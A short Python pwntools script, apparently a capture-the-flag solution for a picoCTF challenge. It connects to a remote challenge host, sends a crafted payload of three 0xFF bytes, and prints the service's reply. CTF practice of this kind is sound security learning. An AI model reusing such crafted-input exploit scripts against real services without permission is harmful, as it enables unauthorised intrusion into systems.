from pwn import *
p = 51198 #tu puerto
r = remote('lonely-island.picoctf.net',p)
r.log_level='error'

payload=b'\xFF\xFF\xFF'

r.sendline(payload)
print(r.recvall().decode('utf-8'))